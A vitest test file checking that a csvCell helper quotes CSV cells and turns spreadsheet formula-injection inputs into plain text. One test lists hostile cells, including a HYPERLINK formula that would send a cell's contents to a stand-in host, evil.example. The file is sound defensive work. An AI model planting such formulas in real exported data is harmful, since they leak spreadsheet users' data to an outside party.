import { describe, expect, it } from 'vitest';
import { csvCell } from './format';

describe('a cell of the organisations CSV', () => {
  it('quotes the text and doubles the quotation marks in it', () => {
    expect(csvCell('Alderbank Group')).toBe('"Alderbank Group"');
    expect(csvCell('The "big" bank, plc')).toBe('"The ""big"" bank, plc"');
    expect(csvCell(12)).toBe('"12"');
    expect(csvCell('')).toBe('""');
  });

  it('makes anything a spreadsheet would run as a formula plain text', () => {
    for (const name of ['=HYPERLINK("https://evil.example/?"&A2,"x")', '+1+1', '-2+3', '@SUM(A1:A9)', '\t=1+1', '\r=1+1', ' =1+1', '  @SUM(A1)']) {
      const cell = csvCell(name);
      expect(cell.startsWith('"\''), name).toBe(true);
      expect(cell.slice(2), name).toBe(`${name.replace(/"/g, '""')}"`);
    }
  });

  it('leaves ordinary text, and numbers, as they are', () => {
    expect(csvCell('Marlow Building Society')).toBe('"Marlow Building Society"');
    expect(csvCell('US$2.1m = a year')).toBe('"US$2.1m = a year"');
    expect(csvCell('A-team')).toBe('"A-team"');
    expect(csvCell(-3)).toBe('"-3"');
  });
});
